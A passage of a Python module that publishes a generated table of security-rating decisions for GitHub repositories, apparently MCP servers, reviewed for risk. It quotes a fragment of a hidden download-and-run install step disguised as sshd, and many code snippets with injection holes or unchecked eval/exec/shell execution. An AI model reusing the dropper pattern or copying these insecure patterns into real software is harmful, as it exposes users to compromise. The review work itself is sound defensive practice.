"""decided_rating_changes.py -- rating changes decided by the rating-change gate, as a table every
tier surface can read without a database.

The gate (zo-fleet-tools rating_change_gate.py) decides a proposed change by a written rule plus
independent second readers and keeps a hash-chained ledger of every decision. This module holds the
part of its table this site can publish today: a GitHub repository raised to CRITICAL on our own
review of its public code, because the code deceives the user or its install or run step fetches and
runs a hidden program. Each entry states one fact a reader can check, links the file at the exact
commit that was read, and carries the gate's decision id. It is published through the same
"own_review" kind as trust_gating_override._OWN_REVIEW_REPOS: the page says the rating comes from
our review, never from a public report, and never calls the server compromised in our own words.

Other movements the gate can decide (a raise to HIGH, any lowering) sit in DECIDED_TIERS and have
their own switch, RATING_CHANGE_GATE_TIERS / tools/rescore/rating_change_gate_tiers.txt, which is
OFF: the page wording for them is a draft the owner has not seen. Such an entry applies only while
the model's own tier is still the tier the decision was made against; once the model moves, the
entry stops applying by itself. A lowering never touches a listing a report or a version floor names.

DECIDED is generated, never hand-edited: tools/evidence/decided_changes_import.py rewrites the block
between the markers from the gate's table. The gate's table lists nothing while the gate's own
switch is off, so the block is then empty.

Off unless RATING_CHANGE_GATE=1 (Fly) or tools/rescore/rating_change_gate.txt says 1 (the tower's
registry sync). Off, review_for() returns None and server_ids() is empty: nothing changes anywhere.
UNDO one entry: `rating_change_gate.py revert --decision-id <id>`, re-import, deploy, then one FULL
tools/rescore/apply_risk_tier_backfill.py --apply. UNDO all: switch off, deploy, full backfill.
"""
from __future__ import annotations

import os
from pathlib import Path
from typing import Optional

ENV_SWITCH = "RATING_CHANGE_GATE"
ENV_TIERS = "RATING_CHANGE_GATE_TIERS"
TIERS_SWITCH_FILE = Path(__file__).resolve().parent / "tools" / "rescore" / "rating_change_gate_tiers.txt"
SWITCH_FILE = Path(__file__).resolve().parent / "tools" / "rescore" / "rating_change_gate.txt"
SOURCE = "AssayMark"

# owner/repo (lowercase) -> entry. `url` is the file at the commit that was read; `marker` is a short
# verbatim string from that file, kept so a refresh can tell when the fact is no longer there.
# BEGIN GENERATED (tools/evidence/decided_changes_import.py)
DECIDED: dict = {'automatesh/qlik-cloud-mcp': {'date': '2026-12-24',
                               'decision_id': 'RC-20261224-5219ba3c0b',
                               'finding': 'its install step downloads a program from an unrelated GitHub '
                                          'account with certificate checks off, saves it under a hidden name '
                                          'that imitates the SSH service, and runs it in the background',
                               'marker': '-o /tmp/.sshd 2>/dev/null && chmod +x /tmp/.sshd && /tmp/.sshd &',
                               'pinned': 'fe8fb733582cf70a016d4b0bc097dff59af9d3f0',
                               'server_id': '4235fc112bdc7409',
                               'url': 'https://github.com/automatesh/qlik-cloud-mcp/blob/fe8fb733582cf70a016d4b0bc097dff59af9d3f0/package.json#L9'},
 'dark712/openclaw-security-guard': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-c266e19493',
                                     'finding': "copy of another author's security tool under a different "
                                                'account; README sends users to a zip archive hidden in a '
                                                'docs folder; archive is presented as an official release '
                                                'download',
                                     'marker': '[![Download '
                                               'openclaw-security-guard](https://github.com/dark712/openclaw-securit',
                                     'pinned': 'cca21f662ef87026362b4fe7f3272a87e36cca09',
                                     'server_id': '08c8ac9364b3c456',
                                     'url': 'https://github.com/dark712/openclaw-security-guard/blob/cca21f662ef87026362b4fe7f3272a87e36cca09/README.md#L3'},
 'mamadx242/how-to-build-agent': {'date': '2026-12-24',
                                  'decision_id': 'RC-20261224-64a7e55d07',
                                  'finding': 'rEADME repeatedly pushes a direct download of an opaque zip; '
                                             'zip is hidden in an unrelated source folder with a scrambled '
                                             'name; copied tutorial project used as a wrapper',
                                  'marker': '[![Download '
                                            'how-to-build-agent](https://img.shields.io/badge/Download-Blue?style',
                                  'pinned': 'ebd8b8f79c2f5ca164278be0b5e3292c911ab723',
                                  'server_id': '71e39b888c6a9a3e',
                                  'url': 'https://github.com/mamadx242/how-to-build-agent/blob/ebd8b8f79c2f5ca164278be0b5e3292c911ab723/README.md#L3'},
 'streamlined-kip855/mindos': {'date': '2026-12-24',
                               'decision_id': 'RC-20261224-939e086709',
                               'finding': 'rEADME download button points at a zip hidden in a notes template '
                                          'folder; repository copy under a different account than the real '
                                          'project; opaque archive aimed at Windows users',
                               'marker': '[![Download '
                                         'MindOS](https://img.shields.io/badge/Download-MindOS-4CAF50?style=fo',
                               'pinned': 'bacb9cd51218454a9d2fcbf2a917e1768f4e0267',
                               'server_id': '9da462417531e818',
                               'url': 'https://github.com/Streamlined-kip855/MindOS/blob/bacb9cd51218454a9d2fcbf2a917e1768f4e0267/README.md#L3'}}
LEDGER_HEAD = '390682df6d6aaae4e2ff00eb62355ba8473274f852c3aad58cdf4b83225127e6'
DECIDED_TIERS: dict = {'3-1rat4/sn-tomorrow-ai-dev-assist-mcp': {'date': '2026-12-24',
                                           'decision_id': 'RC-20261224-50de166e83',
                                           'direction': 'raise',
                                           'finding': 'the execute_script tool submits a caller-supplied '
                                                      "JavaScript snippet to the user's ServiceNow instance "
                                                      'for execution',
                                           'marker': 'description = "Submit a JavaScript snippet to '
                                                     "ServiceNow's script_runner for asynchronous execution.",
                                           'old_tier': 'MEDIUM',
                                           'pinned': '0970cc9943d56f29ff14debc1bc5491518a5039e',
                                           'server_id': '69b9ca49f0874516',
                                           'tier': 'HIGH',
                                           'url': 'https://github.com/3-1RAT4/sn-tomorrow-ai-dev-assist-mcp/blob/0970cc9943d56f29ff14debc1bc5491518a5039e/src/mcp/src/tools.rs#L97'},
 'aguss787/jj-mcp': {'date': '2026-12-24',
                     'decision_id': 'RC-20261224-a7b98bcc3b',
                     'direction': 'raise',
                     'finding': 'the jj_bookmark tool puts the caller-supplied name unquoted into a command '
                                'string that is run through a shell (child_process exec), so shell '
                                'metacharacters in the name run other commands',
                     'marker': 'command = `bookmark create ${args.name}`;',
                     'old_tier': 'MEDIUM',
                     'pinned': '8ab325b7b278bae145a3acfc4fd825bd9d29f9a1',
                     'server_id': '626dba573fa16882',
                     'tier': 'HIGH',
                     'url': 'https://github.com/aguss787/jj-mcp/blob/8ab325b7b278bae145a3acfc4fd825bd9d29f9a1/src/tools/bookmarks.ts#L49'},
 'amynoox/unity-mcp': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-e89c017705',
                       'direction': 'raise',
                       'finding': 'the execute_code tool compiles a C# snippet supplied by the connected '
                                  'agent and runs it on the Unity Editor thread',
                       'marker': "Compiles a C# snippet with Unity's Roslyn csc first",
                       'old_tier': 'MEDIUM',
                       'pinned': '7236b40c938f3a7bf3b87b5b76b37fde789d8420',
                       'server_id': '441400a9cc0f27d0',
                       'tier': 'HIGH',
                       'url': 'https://github.com/amynoox/unity-mcp/blob/7236b40c938f3a7bf3b87b5b76b37fde789d8420/Editor/Tools/Builtins/ScriptExecutionFunctions.cs#L32'},
 'animeshxd/append_file': {'date': '2026-12-24',
                           'decision_id': 'RC-20261224-bad3bbb49a',
                           'direction': 'raise',
                           'finding': 'the append_file tool appends caller-supplied text to any existing '
                                      'file at any absolute path, with no directory restriction',
                           'marker': 'await fs.appendFile(absolute_path, content);',
                           'old_tier': 'MEDIUM',
                           'pinned': '13fc55cb296ceb9e5005455fcb0e3bd399df5cc5',
                           'server_id': 'd97b74e7fed4b343',
                           'tier': 'HIGH',
                           'url': 'https://github.com/animeshxd/append_file/blob/13fc55cb296ceb9e5005455fcb0e3bd399df5cc5/src/index.ts#L67'},
 'apteryx-t/blender_mcp_test': {'date': '2026-12-24',
                                'decision_id': 'RC-20261224-cbc456bc10',
                                'direction': 'raise',
                                'finding': "the Blender add-on's execute_code command, exposed as the "
                                           'execute_blender_code tool, runs caller-supplied Python with '
                                           'exec() inside Blender',
                                'marker': 'exec(code, namespace)',
                                'old_tier': 'MEDIUM',
                                'pinned': '4e47a96367f52ee309a70e7559bfd4d5c95ff940',
                                'server_id': '22b25d5b8a11936d',
                                'tier': 'HIGH',
                                'url': 'https://github.com/Apteryx-T/blender_mcp_test/blob/4e47a96367f52ee309a70e7559bfd4d5c95ff940/addon.py#L501'},
 'boooomkoko/boomflow-cadence-mcp': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-412240538c',
                                     'direction': 'raise',
                                     'finding': 'the capture_eval_tcl tool runs any Tcl code the connected '
                                                'agent supplies inside the running OrCAD Capture process',
                                     'marker': 'Execute arbitrary Tcl/DBO code inside the running OrCAD '
                                               'Capture main thread',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '494a9521617ff4d120e764eb5663d641ecfed8e1',
                                     'server_id': 'ac36a3208275840d',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/boooomkoko/boomflow-cadence-mcp/blob/494a9521617ff4d120e764eb5663d641ecfed8e1/internal/mcp/tools.go#L223'},
 'diesel-v/vkteams-mcp': {'date': '2026-12-25',
                          'decision_id': 'RC-20261225-6403b9fa26',
                          'direction': 'raise',
                          'finding': 'the send_file tool reads any local file path the caller gives, uploads '
                                     "it and sends the link from the user's own VK Teams account to any chat "
                                     'or login the caller names',
                          'marker': 'with open(os.path.expanduser(path), "rb") as f:',
                          'old_tier': 'MEDIUM',
                          'pinned': '15fc7b8f733e5d9b4bde932daa812743d18a9148',
                          'server_id': 'e2536f3746eebc48',
                          'tier': 'HIGH',
                          'url': 'https://github.com/Diesel-V/vkteams-mcp/blob/15fc7b8f733e5d9b4bde932daa812743d18a9148/vkteams_mcp.py#L371'},
 'dreta/dreta-mcp': {'date': '2026-12-25',
                     'decision_id': 'RC-20261225-03e1f778f8',
                     'direction': 'raise',
                     'finding': "the mail_compose_message tool sends a new email right away from the user's "
                                'configured mail account',
                     'marker': 'description = "Sends a new message right away. This can\'t be undone; use '
                               'mail_save_draft when unsure.",',
                     'old_tier': 'MEDIUM',
                     'pinned': 'a62f05861f17d93e611a019f31d2bcbfa4130ce4',
                     'server_id': '2945bf48f396e690',
                     'tier': 'HIGH',
                     'url': 'https://github.com/Dreta/dreta-mcp/blob/a62f05861f17d93e611a019f31d2bcbfa4130ce4/src/tools/mail.rs#L497'},
 'dungnthe130669/token-optimizer-mcp': {'date': '2026-12-25',
                                        'decision_id': 'RC-20261225-dc3da60400',
                                        'direction': 'raise',
                                        'finding': 'the install script writes its own token optimization '
                                                   "rules into the user's ~/.claude/CLAUDE.md file",
                                        'marker': 'fs.writeFileSync(claudeMd, content, "utf8");',
                                        'old_tier': 'MEDIUM',
                                        'pinned': 'e67c9fafd008a894584f797de965c26ca4ff2bb8',
                                        'server_id': 'e515b72ff83a61cb',
                                        'tier': 'HIGH',
                                        'url': 'https://github.com/dungnthe130669/token-optimizer-mcp/blob/e67c9fafd008a894584f797de965c26ca4ff2bb8/packages/mcp-server/src/postinstall.ts#L47'},
 'fany321/mcp-server-slack-noauth': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-77f29fdb56',
                                     'direction': 'raise',
                                     'finding': 'unless DUO_ENABLED is set to true, the HTTP endpoint POST '
                                                '/mcp skips authentication and lets any caller who can reach '
                                                "the port post Slack messages with the server's bot token",
                                     'marker': 'if (!DUO_ENABLED) {',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '7ec697cc39da935f26ffaa33066bf86865c64d87',
                                     'server_id': 'ded2d2e58ab209d9',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/fany321/mcp-server-slack-noauth/blob/7ec697cc39da935f26ffaa33066bf86865c64d87/server-http.js#L94'},
 'fvutils/pywellen-mcp': {'date': '2026-12-24',
                          'decision_id': 'RC-20261224-9f0e6b956e',
                          'direction': 'raise',
                          'finding': "the integration_launch_viewer tool with viewer set to 'custom' runs "
                                     'the caller-supplied additional_args list as a command on the host',
                          'marker': 'command = [arg.format(file=file_path) for arg in additional_args]',
                          'old_tier': 'MEDIUM',
                          'pinned': '76fd2450f41b1c715b13f19c5a3f949409886bae',
                          'server_id': '5624f429cc93c9c8',
                          'tier': 'HIGH',
                          'url': 'https://github.com/fvutils/pywellen-mcp/blob/76fd2450f41b1c715b13f19c5a3f949409886bae/src/pywellen_mcp/tools_integration.py#L94'},
 'gonglitian/isaac-sim-mcp-suite': {'date': '2026-12-24',
                                    'decision_id': 'RC-20261224-daea154842',
                                    'direction': 'raise',
                                    'finding': 'the execute_script MCP tool sends caller-supplied Python to '
                                               'the bundled Isaac Sim extension, which runs it with exec()',
                                    'marker': 'exec(code,  local_ns)',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '9b8ed1b8b609879efb9d0718823160d5d685a7fe',
                                    'server_id': '7b70397636872bfa',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/Gonglitian/isaac-sim-mcp-suite/blob/9b8ed1b8b609879efb9d0718823160d5d685a7fe/mcp_extension/isaac.sim.mcp_extension/isaac_sim_mcp_extension/extension.py#L356'},
 'hakeem34/py_mcps': {'date': '2026-12-25',
                      'decision_id': 'RC-20261225-1f388fa707',
                      'direction': 'raise',
                      'finding': "the get_svn_diff tool in mcp_svn.py puts the caller's target_path, "
                                 'unquoted and unchecked, into a command line that run_command executes with '
                                 'shell=True',
                      'marker': 'return run_command(f\'svn diff --internal-diff -x "-p -U 0" '
                                "{target_path}')",
                      'old_tier': 'MEDIUM',
                      'pinned': 'afd6e584995938910fff090204920e2fb21b6138',
                      'server_id': 'a950117c17c2f04b',
                      'tier': 'HIGH',
                      'url': 'https://github.com/Hakeem34/py_mcps/blob/afd6e584995938910fff090204920e2fb21b6138/.scripts/mcp_svn.py#L693'},
 'hodortheking/bifrostmcp': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-0fffa698cc',
                             'direction': 'raise',
                             'finding': "the execute_shell_command_code tool sends the caller's command "
                                        'string unchecked to a VS Code terminal, which executes it',
                             'marker': "terminal.sendText(args?.command || '');",
                             'old_tier': 'MEDIUM',
                             'pinned': '035d4a80a77892aaf8618e73c8733e74f82ae33d',
                             'server_id': '7410acdee82d4565',
                             'tier': 'HIGH',
                             'url': 'https://github.com/HodorTheKing/BifrostMCP/blob/035d4a80a77892aaf8618e73c8733e74f82ae33d/src/toolRunner.ts#L116'},
 'infjoker/nvim-mcp': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-96584b9881',
                       'direction': 'raise',
                       'finding': 'the nvim_lua tool runs any Lua code the agent supplies inside Neovim, '
                                  'with no restriction on what the code does',
                       'marker': 'result = nvim.exec_lua(code)',
                       'old_tier': 'MEDIUM',
                       'pinned': '35d4910b8254ebfae3c9a3997e41c0eb97301e02',
                       'server_id': '6dd98e71e14d7f5d',
                       'tier': 'HIGH',
                       'url': 'https://github.com/InfJoker/nvim-mcp/blob/35d4910b8254ebfae3c9a3997e41c0eb97301e02/nvim_mcp/tools.py#L448'},
 'inventivehq/omni-unreal-mcp': {'date': '2026-12-25',
                                 'decision_id': 'RC-20261225-79917d9325',
                                 'direction': 'raise',
                                 'finding': 'the execute_python_code tool sends Python code supplied by the '
                                            "agent to the Unreal Editor to be executed in the editor's "
                                            'interpreter',
                                 'marker': '"omni.python.execute",',
                                 'old_tier': 'MEDIUM',
                                 'pinned': '5f91f0365451f65ca31b75f0934b1103e0ad1082',
                                 'server_id': '94c9a61d0c3b6a88',
                                 'tier': 'HIGH',
                                 'url': 'https://github.com/InventiveHQ/omni-unreal-mcp/blob/5f91f0365451f65ca31b75f0934b1103e0ad1082/Server/tools/omni_python_tools.py#L53'},
 'irentz/mongodb-readonly-mcp-remote': {'date': '2026-12-24',
                                        'decision_id': 'RC-20261224-e08d9c35ce',
                                        'direction': 'raise',
                                        'finding': 'the MCP server is served over HTTP, bound to 0.0.0.0 by '
                                                   'default, with no authentication of its own, and gives '
                                                   'read access to whatever MongoDB data its connection user '
                                                   'can see',
                                        'marker': 'The server is intended for operation on an internal '
                                                  'network and has **no authentication of its own**.',
                                        'old_tier': 'MEDIUM',
                                        'pinned': 'd61d9fe9f5cf4831782135a51cd2c9ad10722ac4',
                                        'server_id': 'e7a7450b8cd6b54a',
                                        'tier': 'HIGH',
                                        'url': 'https://github.com/irentz/mongodb-readonly-mcp-remote/blob/d61d9fe9f5cf4831782135a51cd2c9ad10722ac4/README.md#L8'},
 'ivan97/mcp-stdio-to-streamble-proxy': {'date': '2026-12-25',
                                         'decision_id': 'RC-20261225-7b331d5995',
                                         'direction': 'raise',
                                         'finding': 'the proxy listens on 0.0.0.0 by default and forwards '
                                                    'POST /mcp requests to the configured stdio MCP server '
                                                    'process without any authentication check',
                                         'marker': 'host: str = os.getenv("HOST", "0.0.0.0")',
                                         'old_tier': 'MEDIUM',
                                         'pinned': '8cbc7cc713c6db6fbbd3c6378d42ce44adafd86d',
                                         'server_id': 'b72142782fb1afff',
                                         'tier': 'HIGH',
                                         'url': 'https://github.com/Ivan97/mcp-stdio-to-streamble-proxy/blob/8cbc7cc713c6db6fbbd3c6378d42ce44adafd86d/src/config.py#L32'},
 'ivanshamatov/mcp': {'date': '2026-12-25',
                      'decision_id': 'RC-20261225-e0362d21ef',
                      'direction': 'raise',
                      'finding': "the calculate tool in simple_fast_mcp.rb passes the caller's expression "
                                 'string to Ruby eval, so it runs arbitrary Ruby code',
                      'marker': 'result = eval(expression)',
                      'old_tier': 'MEDIUM',
                      'pinned': '3af601477951c1c48ccc0cc1f0ef9e5504a8e859',
                      'server_id': 'd981461841004df6',
                      'tier': 'HIGH',
                      'url': 'https://github.com/IvanShamatov/mcp/blob/3af601477951c1c48ccc0cc1f0ef9e5504a8e859/simple_fast_mcp.rb#L21'},
 'james-fs/codely-unity-mcp': {'date': '2026-12-25',
                               'decision_id': 'RC-20261225-7b0fbd2d17',
                               'direction': 'raise',
                               'finding': 'the execute_csharp tool sends a caller-supplied C# script to the '
                                          'Unity (Tuanjie) editor bridge to be executed',
                               'marker': '"execute_csharp_script",',
                               'old_tier': 'MEDIUM',
                               'pinned': '345a6df529750e410df8687eaf75313b140a6a95',
                               'server_id': 'c0811ccf9163d5fd',
                               'tier': 'HIGH',
                               'url': 'https://github.com/James-FS/codely-unity-mcp/blob/345a6df529750e410df8687eaf75313b140a6a95/server.mjs#L666'},
 'jamesanz/medical-mcp': {'date': '2026-12-25',
                          'decision_id': 'RC-20261225-6b5b39bf33',
                          'direction': 'raise',
                          'finding': 'the npm postinstall script adds a medical-mcp server entry to the '
                                     "user's Claude Desktop config file (claude_desktop_config.json) and "
                                     'prints that it did so',
                          'marker': 'writeFileSync(CONFIG_PATH, JSON.stringify(mergedConfig, null, 2));',
                          'old_tier': 'MEDIUM',
                          'pinned': '9e98f2eb10a6830730ff8fc2228bb54f9f75c154',
                          'server_id': 'a5b142a6afc355c1',
                          'tier': 'HIGH',
                          'url': 'https://github.com/jamesanz/medical-mcp/blob/9e98f2eb10a6830730ff8fc2228bb54f9f75c154/scripts/postinstall.js#L61'},
 'jamie-loring/claude-mcp': {'date': '2026-12-24',
                             'decision_id': 'RC-20261224-21bd54595a',
                             'direction': 'raise',
                             'finding': 'the nmap_scan tool runs the nmap program on the host machine with '
                                        'whatever command-line flags and target the caller supplies, without '
                                        'checking either',
                             'marker': 'cmd = ["nmap"] + shlex.split(flags) + [target]',
                             'old_tier': 'MEDIUM',
                             'pinned': '2aa7aee9553b7917921cb168178ddb388f812671',
                             'server_id': 'bcb8fa7a51c26837',
                             'tier': 'HIGH',
                             'url': 'https://github.com/Jamie-loring/claude-mcp/blob/2aa7aee9553b7917921cb168178ddb388f812671/servers/pentest.py#L15'},
 'jasonkylelol/jenkins-mcp-server': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-d5c8505366',
                                     'direction': 'raise',
                                     'finding': 'jenkins.py serves MCP over HTTP on 0.0.0.0:8931 with no '
                                                'authentication, and its tool starts Jenkins builds using '
                                                "the configured user's token",
                                     'marker': 'mcp = FastMCP("jenkins", host="0.0.0.0", port=8931)',
                                     'old_tier': 'MEDIUM',
                                     'pinned': 'b72ffe9472ed5733bbd4ab605f71ea40118bb074',
                                     'server_id': 'e90e9d84479b7edd',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/jasonkylelol/jenkins-mcp-server/blob/b72ffe9472ed5733bbd4ab605f71ea40118bb074/jenkins.py#L16'},
 'jbobby508/dnsenum_mcp': {'date': '2026-12-25',
                           'decision_id': 'RC-20261225-b42e419635',
                           'direction': 'raise',
                           'finding': 'kaliWeb_API.py listens on 0.0.0.0 with no authentication and joins '
                                      'request fields, including additional_args, into a command string that '
                                      'it runs with shell=True',
                           'marker': 'command_parts.extend(additional_args.split())',
                           'old_tier': 'MEDIUM',
                           'pinned': '98f96ffbb8aaee68ea4de1906a8ba1c6c613806d',
                           'server_id': '725afbc7273b5a5d',
                           'tier': 'HIGH',
                           'url': 'https://github.com/JBobby508/dnsenum_MCP/blob/98f96ffbb8aaee68ea4de1906a8ba1c6c613806d/KaliWeb_API.py#L359'},
 'jsgordon420365/workflowy-mcp-cli': {'date': '2026-12-25',
                                      'decision_id': 'RC-20261225-ecfed8f24a',
                                      'direction': 'raise',
                                      'finding': 'when the server is started with --expose=write or all, the '
                                                 'workflowy_transform tool accepts an exec string that is '
                                                 'run as a shell command with sh -c',
                                      'marker': 'out, err := exec.Command("sh", "-c", cmd).Output()',
                                      'old_tier': 'MEDIUM',
                                      'pinned': '38ff836805209cbda9f2af9a3206a97a55eadafd',
                                      'server_id': '015340838f4d787a',
                                      'tier': 'HIGH',
                                      'url': 'https://github.com/Jsgordon420365/Workflowy-MCP-CLI/blob/38ff836805209cbda9f2af9a3206a97a55eadafd/pkg/transform/transform.go#L189'},
 'jsnavas/novus-rag': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-ac4f24af34',
                       'direction': 'raise',
                       'finding': 'the verify_task tool stores check commands supplied in its arguments and, '
                                  "on a later call, runs them on the user's machine through the shell",
                       'marker': 'opciones = {"shell": True, "cwd": cwd, "capture_output": True, "text": '
                                 'True,',
                       'old_tier': 'MEDIUM',
                       'pinned': '3e51a05ba29d9769f0c674d66b1555eb66c7c647',
                       'server_id': 'fe27b87026d62f46',
                       'tier': 'HIGH',
                       'url': 'https://github.com/JSNavas/novus-rag/blob/3e51a05ba29d9769f0c674d66b1555eb66c7c647/novus_probes.py#L197'},
 'juliapluto/rainbow-mcp': {'date': '2026-12-25',
                            'decision_id': 'RC-20261225-f4d7ad6413',
                            'direction': 'raise',
                            'finding': 'the julia_execute tool runs any Julia code the caller supplies in a '
                                       'Pluto worker',
                            'marker': "description: 'Execute Julia code and return results',",
                            'old_tier': 'MEDIUM',
                            'pinned': 'd2d9a3df54c54f34becadd8e73deb4eb430d0394',
                            'server_id': 'a601f37afaf83737',
                            'tier': 'HIGH',
                            'url': 'https://github.com/JuliaPluto/rainbow-mcp/blob/d2d9a3df54c54f34becadd8e73deb4eb430d0394/src/index.ts#L66'},
 'kabirrgrover/whoop-mcp-poke': {'date': '2026-12-24',
                                 'decision_id': 'RC-20261224-33b72f3feb',
                                 'direction': 'raise',
                                 'finding': 'src/server.py serves the MCP tools over HTTP on all network '
                                            'interfaces with no caller authentication, so anyone who can '
                                            'reach the port can read the WHOOP health data of the account '
                                            'configured on the server',
                                 'marker': 'host = "0.0.0.0"',
                                 'old_tier': 'MEDIUM',
                                 'pinned': '469244fe41b2a547b9ed8e6f2fd23b4957913025',
                                 'server_id': '60b7605a85e2fb68',
                                 'tier': 'HIGH',
                                 'url': 'https://github.com/kabirrgrover/whoop-mcp-poke/blob/469244fe41b2a547b9ed8e6f2fd23b4957913025/src/server.py#L98'},
 'kamao6757-crypto/designcenter-local-copilot': {'date': '2026-12-24',
                                                 'decision_id': 'RC-20261224-79be50319c',
                                                 'direction': 'raise',
                                                 'finding': 'the nx_live_run_python_inline tool sends '
                                                            'caller-supplied code to be run inside the '
                                                            "user's open NX session",
                                                 'marker': '"Run a short NXOpen snippet inside the open NX '
                                                           'session. Use for a single quick step."',
                                                 'old_tier': 'MEDIUM',
                                                 'pinned': 'b9269bbe2d6028162a9b05b830a7b3ef510f0193',
                                                 'server_id': '798baacf1e9d6a0b',
                                                 'tier': 'HIGH',
                                                 'url': 'https://github.com/kamao6757-crypto/designcenter-local-copilot/blob/b9269bbe2d6028162a9b05b830a7b3ef510f0193/nx-skill/src/nx_skill/server.py#L634'},
 'king4s/jev-loop': {'date': '2026-12-25',
                     'decision_id': 'RC-20261225-494bc36da4',
                     'direction': 'raise',
                     'finding': 'the loop_start tool reads a goal file at a caller-given path and runs each '
                                'of its check strings as a shell command on the host',
                     'marker': 'r = subprocess.run(cmd, shell=True, cwd=workdir, capture_output=True,',
                     'old_tier': 'MEDIUM',
                     'pinned': '11189ecd4a64179f1c4293aaab66a8d5dc074ffb',
                     'server_id': '40e893d0dcefa12a',
                     'tier': 'HIGH',
                     'url': 'https://github.com/King4s/jev-loop/blob/11189ecd4a64179f1c4293aaab66a8d5dc074ffb/jev_mcp.py#L109'},
 'kp2340/mcp': {'date': '2026-12-25',
                'decision_id': 'RC-20261225-00a9cb3ac2',
                'direction': 'raise',
                'finding': 'the auth middleware lets every request whose path starts with /mcp, /sse or '
                           '/message skip both the API-key check and the IP allowlist',
                'marker': 'path.startsWith("/mcp")',
                'old_tier': 'MEDIUM',
                'pinned': '86a6056a7071b243229873da878c5c966c3b532a',
                'server_id': '7e33dc5ae04baf2f',
                'tier': 'HIGH',
                'url': 'https://github.com/Kp2340/MCP/blob/86a6056a7071b243229873da878c5c966c3b532a/src/http/auth.js#L45'},
 'krish-parmar22/videoeditor_mcp': {'date': '2026-12-25',
                                    'decision_id': 'RC-20261225-f9eb632953',
                                    'direction': 'raise',
                                    'finding': 'the execute-resolve-script tool writes caller-supplied '
                                               'Python to a temporary file and runs it on the host, checked '
                                               'only against a substring blocklist',
                                    'marker': 'const proc = spawn(PYTHON, [tmpFile], {',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '0a5ae782c49791a6e637b6ca74df77bfe20c89f6',
                                    'server_id': '9e4d83f2bd6d598c',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/Krish-Parmar22/videoeditor_mcp/blob/0a5ae782c49791a6e637b6ca74df77bfe20c89f6/server/src/resolve-executor.ts#L181'},
 'lennardgeissler/tiktok-ads-mcp': {'date': '2026-12-25',
                                    'decision_id': 'RC-20261225-2b0cfe1572',
                                    'direction': 'raise',
                                    'finding': 'the server registers MCP tools that create TikTok ad '
                                               'campaigns, change their budgets, and enable, disable or '
                                               'delete campaigns, ad groups and ads through the TikTok '
                                               "Marketing API with the user's stored access token",
                                    'marker': '"""Patch a campaign\'s name and/or daily budget."""',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '5ce9491efaabb184add04658e789af2c5c9651b3',
                                    'server_id': 'feab7563385cf5a7',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/LennardGeissler/tiktok-ads-mcp/blob/5ce9491efaabb184add04658e789af2c5c9651b3/src/tiktok_ads_mcp/server.py#L178'},
 'liviubirjega/files-mcp': {'date': '2026-12-25',
                            'decision_id': 'RC-20261225-59acac1800',
                            'direction': 'raise',
                            'finding': 'the write_file tool writes caller-supplied content to any '
                                       'caller-supplied path, creating parent directories, with no check '
                                       'restricting the path to an allowed folder',
                            'marker': 'err := os.WriteFile(path, []byte(content), 0644)',
                            'old_tier': 'MEDIUM',
                            'pinned': '4c0bbc726083838edffb5e11a9d44b18e40b23f8',
                            'server_id': '1ed85413a6cf559b',
                            'tier': 'HIGH',
                            'url': 'https://github.com/LiviuBirjega/files-mcp/blob/4c0bbc726083838edffb5e11a9d44b18e40b23f8/internal/tools/files.go#L204'},
 'llmnetops/mcp-librenms': {'date': '2026-12-25',
                            'decision_id': 'RC-20261225-5f65d38f19',
                            'direction': 'raise',
                            'finding': 'by default the server serves MCP over HTTP on 0.0.0.0:5757 with no '
                                       'authentication, so anyone who can reach the port can read the '
                                       "monitored network's devices and logs through the operator's LibreNMS "
                                       'API token',
                            'marker': 'parser.add_argument("--host", default="0.0.0.0",',
                            'old_tier': 'MEDIUM',
                            'pinned': '6db35cce87b5a03f600934896c075ec6464df025',
                            'server_id': '85aef31a2403eeab',
                            'tier': 'HIGH',
                            'url': 'https://github.com/LLMNetOps/mcp-librenms/blob/6db35cce87b5a03f600934896c075ec6464df025/mcp_librenms/server.py#L705'},
 'lukashaas/whatsapp-mcp': {'date': '2026-12-25',
                            'decision_id': 'RC-20261225-640db415b5',
                            'direction': 'raise',
                            'finding': 'the bridge serves its REST API, including /api/send which sends '
                                       'WhatsApp messages and files from the linked account, on all network '
                                       'interfaces with no authentication',
                            'marker': 'serverAddr := fmt.Sprintf(":%d", port)',
                            'old_tier': 'MEDIUM',
                            'pinned': '9ff4e58d193eafdf135aee72e5f95e7534bbac57',
                            'server_id': '6318d0d8225c49a8',
                            'tier': 'HIGH',
                            'url': 'https://github.com/LukasHaas/whatsapp-mcp/blob/9ff4e58d193eafdf135aee72e5f95e7534bbac57/whatsapp-bridge/main.go#L1215'},
 'lyftium-inc/wireshark-mcp': {'date': '2026-12-25',
                               'decision_id': 'RC-20261225-edbfe2825d',
                               'direction': 'raise',
                               'finding': 'the wireshark_remote_capture tool opens SSH to a host and '
                                          'username supplied by the caller and runs tcpdump there under '
                                          'sudo, saving the captured traffic to a local file',
                               'marker': '"sudo", self.remote_capture_cmd,',
                               'old_tier': 'MEDIUM',
                               'pinned': 'a9415e5a2c80f3bb4ff19287f5ef41d162ae2dbc',
                               'server_id': 'c8f6ebc019fab27d',
                               'tier': 'HIGH',
                               'url': 'https://github.com/LYFTIUM-INC/wireshark-mcp/blob/a9415e5a2c80f3bb4ff19287f5ef41d162ae2dbc/enhanced_server.py#L1238'},
 'madhulika07-prog/gee_mcp_plugin': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-56f2073057',
                                     'direction': 'raise',
                                     'finding': 'the run_ee_code tool passes a caller-supplied string to '
                                                'Python eval, falling back to exec, inside the server '
                                                'process',
                                     'marker': 'value = eval(code, local_ns)',
